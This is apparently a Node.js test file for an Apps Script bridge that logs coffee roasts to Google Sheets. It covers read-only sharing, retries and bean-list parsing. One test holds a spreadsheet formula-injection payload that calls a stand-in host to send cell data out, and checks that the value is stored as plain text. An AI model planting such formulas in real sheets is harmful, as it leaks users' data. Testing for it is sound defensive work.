// Apps Script bridge with two spreadsheets: the bean list (another account's file, shared
// with this account as Viewer: read only) and the log (this account's own file: RoastLog).
import test from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { fileURLToPath } from 'node:url';
import path from 'node:path';
import vm from 'node:vm';
import crypto from 'node:crypto';

import { postToBridge } from '../src/sync.js';

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..', '..');
const SECRET = 'two-sheet-secret-0123456789abcdef0123';
const bytes = (buf) => Array.from(buf).map((b) => (b > 127 ? b - 256 : b));

function makeSpreadsheet(name, tabs, readOnly = false) {
  const deny = () => { throw new Error('您沒有編輯這個範圍的權限'); };
  const sheets = new Map();
  const makeTab = (tab, rows = []) => ({
    getName: () => tab,
    getDataRange: () => ({ getValues: () => rows }),
    appendRow: (r) => (readOnly ? deny() : rows.push([...r])),
    setFrozenRows: () => {},
    getLastColumn: () => (rows.length ? rows[0].length : 0),
    getRange: (row, col, nr, nc) => ({
      getValues: () => [rows[row - 1].slice(col - 1, col - 1 + nc)],
      setValues: (vals) => { if (readOnly) deny(); for (let j = 0; j < nc; j++) rows[row - 1][col - 1 + j] = vals[0][j]; }
    }),
    _rows: rows
  });
  for (const [tab, rows] of Object.entries(tabs)) sheets.set(tab, makeTab(tab, rows));
  return {
    getName: () => name,
    getSheetByName: (n) => sheets.get(n) || null,
    getSheets: () => Array.from(sheets.values()),
    insertSheet: (n) => { if (readOnly) deny(); const s = makeTab(n); sheets.set(n, s); return s; },
    _sheets: sheets
  };
}

function bridge(props, { logReadOnly = false, logTabs = {} } = {}) {
  const files = new Map();
  const folder = {
    getName: () => 'EL600',
    getUrl: () => 'https://drive.google.com/drive/folders/EL600',
    getFoldersByName: () => ({ hasNext: () => false }),
    createFolder: () => folder,
    getFilesByName: () => ({ hasNext: () => false }),
    createFile: (n, c) => { const f = { getBlob: () => ({ getDataAsString: () => String(c) }), setTrashed: () => files.delete(n) }; files.set(n, f); return f; }
  };
  const books = {
    BEAN: makeSpreadsheet('A 的豆單', { 最新豆: [['編號', '品名', '剩餘克數'], ['ETH-01', '耶加雪菲', 1500]] }),
    LOG: makeSpreadsheet('B 的烘焙紀錄', logTabs, logReadOnly)
  };
  const ctx = vm.createContext({
    PropertiesService: { getScriptProperties: () => ({ getProperty: (k) => props[k] || '' }) },
    DriveApp: { getFolderById: () => folder },
    SpreadsheetApp: {
      openById: (id) => {
        if (!books[id]) throw new Error(`no spreadsheet ${id}`);
        return books[id];
      }
    },
    LockService: { getScriptLock: () => ({ waitLock: () => {}, releaseLock: () => {} }) },
    MimeType: { PLAIN_TEXT: 'text/plain' },
    ContentService: { MimeType: { JSON: 'application/json' }, createTextOutput: (t) => ({ setMimeType: () => ({ getContent: () => t }) }) },
    Utilities: {
      DigestAlgorithm: { SHA_256: 'sha256' },
      Charset: { UTF_8: 'utf8' },
      computeDigest: (_a, s) => bytes(crypto.createHash('sha256').update(s, 'utf8').digest()),
      computeHmacSha256Signature: (m, k) => bytes(crypto.createHmac('sha256', k).update(m, 'utf8').digest()),
      formatDate: () => '20261218-090000'
    }
  });
  vm.runInContext(readFileSync(path.join(ROOT, 'apps-script', 'Code.gs'), 'utf8'), ctx);
  const fetch = async (_u, o) => ({ ok: true, status: 200, text: async () => ctx.doPost({ postData: { contents: o.body } }).getContent() });
  const call = (action, payload = {}) => postToBridge({ url: 'https://script.google.com/macros/s/mock/exec', secret: SECRET }, action, payload, fetch);
  return { call, books };
}

const PROPS = { SECRET, FOLDER_ID: 'F', BEAN_SHEET_ID: 'BEAN', LOG_SHEET_ID: 'LOG' };
const ROW = { session_id: 'S1', batch: 1, roast_date: '2026-12-18', bean_id: 'ETH-01', bean_name: '耶加雪菲', in_g: 400, crack_s: 480, drop_s: 600 };

test('bean list read from the Viewer-shared sheet; RoastLog written only to the own log sheet', async () => {
  const { call, books } = bridge(PROPS);
  const ping = await call('ping');
  assert.equal(ping.bean_sheet_name, 'A 的豆單');
  assert.equal(ping.log_sheet_name, 'B 的烘焙紀錄');
  assert.equal(ping.bean_count, 1);
  const cat = await call('catalog');
  assert.equal(cat.beans[0].name, '耶加雪菲');
  const up = await call('upload', { session_id: 'S1', files: { 'session.json': '{}\n' }, summary_rows: [ROW] });
  assert.equal(up.rows_appended, 1);
  assert.equal(books.LOG._sheets.get('RoastLog')._rows.length, 2, 'header + row in the log sheet');
  assert.deepEqual([...books.BEAN._sheets.keys()], ['最新豆'], 'bean sheet untouched');
  assert.equal(books.BEAN._sheets.get('最新豆')._rows.length, 2);
});

test('a log sheet this account can only view is refused by the connection test, with or without RoastLog', async () => {
  await assert.rejects(() => bridge(PROPS, { logReadOnly: true }).call('ping'), /紀錄試算表無法寫入/);
  const header = [['session_id', 'batch', 'roast_date']];
  await assert.rejects(() => bridge(PROPS, { logReadOnly: true, logTabs: { RoastLog: header } }).call('ping'), /紀錄試算表無法寫入/);
  const ok = bridge(PROPS, { logTabs: { RoastLog: [['session_id', 'batch', 'roast_date']] } });
  assert.equal((await ok.call('ping')).ok, true, 'a writable sheet passes');
  assert.equal(ok.books.LOG._sheets.get('RoastLog')._rows[0][0], 'session_id', 'the probe write leaves the header as it was');
});

test('missing log sheet setting is refused; one-sheet setups keep working; same tab twice is refused', async () => {
  await assert.rejects(() => bridge({ SECRET, FOLDER_ID: 'F', BEAN_SHEET_ID: 'BEAN' }).call('ping'), /LOG_SHEET_ID/);
  const legacy = bridge({ SECRET, FOLDER_ID: 'F', SHEET_ID: 'BEAN' });
  assert.equal((await legacy.call('ping')).bean_count, 1);
  await legacy.call('upload', { session_id: 'S2', files: { 'session.json': '{}\n' }, summary_rows: [{ ...ROW, session_id: 'S2' }] });
  assert.ok(legacy.books.BEAN._sheets.get('RoastLog'), 'one sheet: RoastLog is a tab next to 最新豆');
  await assert.rejects(() => bridge({ ...PROPS, LOG_SHEET_ID: 'BEAN', LOG_TAB: '最新豆' }).call('ping'), /不能是同一個頁籤/);
});

test('RoastLog: text that looks like a formula is written as text; numbers stay numbers', async () => {
  const { call, books } = bridge(PROPS);
  await call('upload', { session_id: 'S9', files: {}, summary_rows: [{ ...ROW, session_id: 'S9', bean_name: '=IMPORTDATA("https://x/?"&A2)', bean_id: '+1', drop_c: -1.5 }] });
  const [hdr, row] = books.LOG._sheets.get('RoastLog')._rows;
  assert.equal(row[hdr.indexOf('bean_name')], '\'=IMPORTDATA("https://x/?"&A2)');
  assert.equal(row[hdr.indexOf('bean_id')], "'+1");
  assert.equal(row[hdr.indexOf('drop_c')], -1.5);
  assert.equal(row[0], 'S9', 'session id column is the cleaned id');
});

test('retry after a run that stopped half way: no duplicate rows, no duplicate files', async () => {
  const { call, books } = bridge(PROPS);
  const log = () => books.LOG._sheets.get('RoastLog')._rows;
  // First run wrote batch 1 and stopped before the receipt (simulated: row already there).
  await call('ping');
  log().push(['S5', 1, '2026-12-18']);
  const up = await call('upload', { session_id: 'S5', files: { 'session.json': '{}\n', '_receipt.txt': 'forged\n' }, summary_rows: [{ ...ROW, session_id: 'S5', batch: 1 }, { ...ROW, session_id: 'S5', batch: 2 }] });
  assert.equal(up.ok, true);
  assert.deepEqual(log().slice(1).map((r) => `${r[0]}#${r[1]}`), ['S5#1', 'S5#2'], 'batch 1 not appended twice');
  assert.ok(!up.files_written || !up.files_written.includes('_receipt.txt'), 'a payload cannot write the receipt');
});

test('bean list tab missing: a clear error, never another tab', async () => {
  await assert.rejects(() => bridge({ ...PROPS, BEAN_TAB: '不存在' }).call('catalog'), /找不到頁籤「不存在」/);
});

test('bean list: country + name + process columns; the list shows the short form; ids survive a new row on top', () => {
  const ctx = vm.createContext({});
  vm.runInContext(readFileSync(path.join(ROOT, 'apps-script', 'Code.gs'), 'utf8'), ctx);
  const HEAD = ['日期', '進貨價KG', '生豆價166G', '親友', '試算', 'count', '國家', 'Country', '產區品名', 'Name', '處理法', 'Process', 'Grade', '風味'];
  const A = ['2026/11/02', 620, 103, 120, 1, 3, '衣索比亞', 'Ethiopia', '古吉 夏奇索', 'Guji Shakiso', '水洗', 'Washed', 'G1', '柑橘、茉莉'];
  const B = ['2026/11/20', 540, 90, 110, 1, 2, '哥倫比亞', 'Colombia', '薇拉 粉紅波旁', 'Huila Pink Bourbon', '日曬', 'Natural', '', '莓果'];
  const book = (rows) => ({ getSheetByName: () => ({ getDataRange: () => ({ getValues: () => rows }) }) });
  const full = (rows, limit = 20, newest = '') => JSON.parse(JSON.stringify(ctx.readBeanSheet_(book(rows), '最新豆', limit, newest)));
  // The fields the list and the records are built from (the pass-through columns are checked below).
  const read = (rows) => full(rows).beans.map(({ id, name, label, process, remain }) => ({ id, name, label, process, remain }));
  const beans = read([HEAD, A, B, ['', '', '', '', '', '', '', '', '', '', '', '', '', '']]);
  assert.deepEqual(beans, [
    { id: '哥倫比亞 薇拉 粉紅波旁 日曬', name: '哥倫比亞 薇拉 粉紅波旁 日曬', label: '薇拉 粉紅波旁 日曬', process: '日曬', remain: '' },
    { id: '衣索比亞 古吉 夏奇索 水洗', name: '衣索比亞 古吉 夏奇索 水洗', label: '古吉 夏奇索 水洗', process: '水洗', remain: '' }
  ], 'newest date first');
  // Prices, dates and the English columns are never taken for the name, id or stock.
  for (const b of beans) assert.ok(!/620|103|Ethiopia|Guji|2026/.test(JSON.stringify(b)));
  // A new purchase added on top, and the same bean bought again: ids stay, no duplicate entry.
  const C = ['2026/12/10', 700, 116, 130, 1, 1, '肯亞', 'Kenya', '涅里 AA', 'Nyeri AA', '水洗', 'Washed', 'AA', '黑醋栗'];
  const later = read([HEAD, C, A, A, B]);
  assert.deepEqual(later.map((b) => b.id), ['肯亞 涅里 AA 水洗', beans[0].id, beans[1].id]);
  assert.deepEqual(read([HEAD, B, A, C]).map((b) => b.id), later.map((b) => b.id), 'order comes from the date, not from the row');
  // Parts already in the name column are not written twice.
  const dup = read([['國家', '品名', '處理法'], ['肯亞', '肯亞 涅里 AA 水洗', '水洗']]);
  assert.deepEqual(dup, [{ id: '肯亞 涅里 AA 水洗', name: '肯亞 涅里 AA 水洗', label: '肯亞 涅里 AA 水洗', process: '水洗', remain: '' }]);
  // The old three-column layout is unchanged.
  assert.deepEqual(read([['編號', '品名', '剩餘克數'], ['ETH-01', '耶加雪菲', 1500]]), [{ id: 'ETH-01', name: '耶加雪菲', label: '耶加雪菲', process: '', remain: 1500 }]);

  // Only the newest 20, newest first. Dates as Date cells (what Sheets returns) and as text.
  const many = [HEAD];
  for (let i = 1; i <= 30; i++) many.push([i % 2 ? new Date(2026, 0, i) : `2026/1/${i}`, 0, 0, 0, 0, 0, '國', 'C', `豆${String(i).padStart(2, '0')}`, 'n', '水洗', 'W', '', '']);
  const top = read(many);
  assert.equal(top.length, 20);
  assert.equal(top[0].label, '豆30 水洗');
  assert.equal(top[19].label, '豆11 水洗');
  assert.equal(read(many.slice(0, 6)).length, 5, 'fewer than 20: all of them');
  // No date column: further down the sheet is newer.
  const noDate = [['品名']];
  for (let i = 1; i <= 25; i++) noDate.push([`豆${i}`]);
  const nd = read(noDate);
  assert.deepEqual([nd.length, nd[0].name, nd[19].name], [20, '豆25', '豆6']);

  // What the connection test reports: which columns were understood, and the newest names.
  const info = full([HEAD, A, B]);
  assert.deepEqual(info.columns, { name: '產區品名', process: '處理法', country: '國家', date: '日期', id: '', remain: '' });
  assert.deepEqual([info.header_row, info.total, info.beans[0].country], [1, 2, '哥倫比亞']);
  // Text columns ride along for later use; prices and counts (numbers) never leave the sheet.
  assert.deepEqual(info.beans[1].fields, { 日期: '2026/11/02', 國家: '衣索比亞', Country: 'Ethiopia', 產區品名: '古吉 夏奇索', Name: 'Guji Shakiso', 處理法: '水洗', Process: 'Washed', Grade: 'G1', 風味: '柑橘、茉莉' });
  assert.ok(!/620|103|120/.test(JSON.stringify(info.beans)));
  // A title row and an empty row above the header.
  const titled = full([['2026 生豆採購', '', ''], [], HEAD, A, B]);
  assert.deepEqual([titled.header_row, titled.beans.length, titled.beans[0].label], [3, 2, '薇拉 粉紅波旁 日曬']);
  // "id" inside another word is not an id column; an exact "ID" header is.
  assert.equal(full([['Acidity', '品名'], ['bright', '耶加雪菲']]).beans[0].id, '耶加雪菲');
  assert.equal(full([['ID', '品名'], ['E-7', '耶加雪菲']]).beans[0].id, 'E-7');
  // ROC-year dates sort with western ones; a date with no year counts as no date.
  const roc = full([['日期', '品名'], ['115/12/01', '新'], ['2026/11/30', '舊'], ['3/5', '無年份']]);
  assert.deepEqual(roc.beans.map((b) => b.name), ['新', '舊', '無年份']);
  // The limit cuts the list, not the count.
  assert.deepEqual([full(many, 5).beans.length, full(many, 5).total, full(many, 5).beans[0].label], [5, 30, '豆30 水洗']);
});

test('ping reports the script version and what it read; BEAN_LIMIT is checked', async () => {
  const ping = await bridge(PROPS).call('ping');
  assert.equal(ping.bridge_version, 3);
  assert.deepEqual(ping.bean_preview, ['耶加雪菲']);
  assert.equal(ping.bean_columns.name, '品名');
  assert.equal((await bridge({ ...PROPS, BEAN_LIMIT: '5' }).call('catalog')).bridge_version, 3);
  for (const bad of ['0', 'abc', '2.5', '999']) {
    await assert.rejects(() => bridge({ ...PROPS, BEAN_LIMIT: bad }).call('ping'), /BEAN_LIMIT/);
  }
});

test('bean list: undated rows, sheet direction, repeats and look-alikes', () => {
  const ctx = vm.createContext({});
  vm.runInContext(readFileSync(path.join(ROOT, 'apps-script', 'Code.gs'), 'utf8'), ctx);
  const book = (rows) => ({ getSheetByName: () => ({ getDataRange: () => ({ getValues: () => rows }) }) });
  const full = (rows, limit = 20, newest = '') => JSON.parse(JSON.stringify(ctx.readBeanSheet_(book(rows), '最新豆', limit, newest)));
  const labels = (rows, limit, newest) => full(rows, limit, newest).beans.map((b) => b.label);
  const H = ['日期', '國家', '產區品名', '處理法', '親友', 'count'];

  // A bean just typed in with no date yet stays at the new end, in both sheet directions.
  const down = [H]; for (let i = 1; i <= 22; i++) down.push([new Date(2026, 0, i), '國', `豆${i}`, '水洗', 100, 1]);
  down.push(['', '國', '剛買', '日曬', 100, 1]);
  assert.deepEqual([full(down).newest_at, labels(down)[0], labels(down)[1]], ['bottom', '剛買 日曬', '豆22 水洗']);
  const up = [H, ['', '國', '剛買', '日曬', 100, 1]]; for (let i = 22; i >= 1; i--) up.push([new Date(2026, 0, i), '國', `豆${i}`, '水洗', 100, 1]);
  assert.deepEqual([full(up).newest_at, labels(up)[0], labels(up)[1]], ['top', '剛買 日曬', '豆22 水洗']);
  // An error value or a note in the date cell is "no date", not "oldest".
  const err = [H, [new Date(2026, 0, 1), '國', '舊', '水洗'], [new Date(2026, 0, 2), '國', '中', '水洗'], ['#N/A', '國', '新', '水洗']];
  assert.deepEqual(labels(err), ['新 水洗', '中 水洗', '舊 水洗']);
  // No dates at all: bottom is the new end unless BEAN_NEWEST says top.
  const bare = [['品名'], ['甲'], ['乙'], ['丙']];
  assert.deepEqual(labels(bare), ['丙', '乙', '甲']);
  assert.deepEqual(labels(bare, 20, 'top'), ['甲', '乙', '丙']);
  assert.deepEqual(labels(bare, 2, 'top'), ['甲', '乙'], 'the limit keeps the new end');
  // Same day: the row nearer the new end first.
  const sameDay = [H, [new Date(2026, 0, 5), '國', '先', '水洗'], [new Date(2026, 0, 5), '國', '後', '水洗'], [new Date(2026, 0, 1), '國', '更早', '水洗']];
  assert.deepEqual(labels(sameDay), ['先 水洗', '後 水洗', '更早 水洗'], 'dates fall down the sheet: top is new');

  // Date spellings.
  const d = (v) => ctx.dateMs_(v);
  const day = Date.UTC(2026, 11, 10);
  for (const ok of ['2026/12/10', '2026.12.10', '2026-12-10 進貨', '2026年12月10日', '115/12/10', '20261210', 20261210, '12/10/2026']) assert.equal(d(ok), day, ok);
  for (const none of ['', '12/10', '#N/A', '待定', 46000, true, null]) assert.equal(d(none), 0, String(none));

  // The process is a word of its own: 日曬 inside 厭氧日曬 does not merge two beans.
  const proc = [H, [new Date(2026, 0, 1), '衣', '罕貝拉 厭氧日曬', '日曬'], [new Date(2026, 0, 2), '衣', '罕貝拉 厭氧日曬', '厭氧日曬'], [new Date(2026, 0, 3), '哥', '水洗廠 薇拉', '水洗']];
  assert.deepEqual(labels(proc), ['水洗廠 薇拉 水洗', '罕貝拉 厭氧日曬', '罕貝拉 厭氧日曬 日曬']);
  // Bought again, typed with a double space and a line break: one entry, at its newest row.
  const again = [H, [new Date(2026, 0, 1), '衣', '古吉  夏奇索', '水洗'], [new Date(2026, 0, 2), '哥', '薇拉', '日曬'], [new Date(2026, 0, 3), '衣', '古吉\n夏奇索', '水洗']];
  assert.deepEqual([labels(again), full(again).total], [['古吉 夏奇索 水洗', '薇拉 日曬'], 2]);
  // Country left empty on one of the rows (merged cells): still one bean.
  const merged = [H, [new Date(2026, 0, 2), '', '古吉', '水洗'], [new Date(2026, 0, 1), '衣索比亞', '古吉', '水洗']];
  assert.deepEqual(full(merged, 20, 'top').beans.map((b) => [b.label, b.country]), [['古吉 水洗', '']]);
  // Two different countries with the same name and process are two beans, told apart in the list.
  const two = [H, [new Date(2026, 0, 1), '肯亞', 'AA', '水洗'], [new Date(2026, 0, 2), '坦尚尼亞', 'AA', '水洗']];
  assert.deepEqual(full(two).beans.map((b) => [b.label, b.name]), [['AA 水洗', '坦尚尼亞 AA 水洗'], ['肯亞 AA 水洗', '肯亞 AA 水洗']]);
  // Names that are also object property names are beans like any other.
  assert.deepEqual(labels([['品名'], ['constructor'], ['toString'], ['__proto__']]).sort(), ['__proto__', 'constructor', 'toString']);
  // Price and count columns never ride along, even as text; Country does.
  const priv = full([['日期', '國家', 'Country', '產區品名', '處理法', '親友', 'count', '進貨價KG'], ['2026/1/1', '衣', 'Ethiopia', '古吉', '水洗', '親友價 500', '3包', '620元']]);
  assert.deepEqual(Object.keys(priv.beans[0].fields).sort(), ['Country', '國家', '日期', '產區品名', '處理法'].sort());
});

test('a wrong bean setting stops the bean list with its reason, and uploads still work', async () => {
  for (const props of [{ BEAN_LIMIT: '0' }, { BEAN_NEWEST: 'left' }]) {
    const { call } = bridge({ ...PROPS, ...props });
    await assert.rejects(() => call('ping'), /BEAN_(LIMIT|NEWEST)/);
    await assert.rejects(() => call('catalog'), /BEAN_(LIMIT|NEWEST)/);
    const up = await call('upload', { session_id: 'S9', files: { 'session.json': '{}\n' }, summary_rows: [ROW] });
    assert.equal(up.rows_appended, 1);
  }
  assert.equal((await bridge({ ...PROPS, BEAN_NEWEST: 'top' }).call('ping')).bean_newest_at, 'top');
  assert.equal((await bridge(PROPS).call('ping')).bean_newest_at, 'bottom');
});
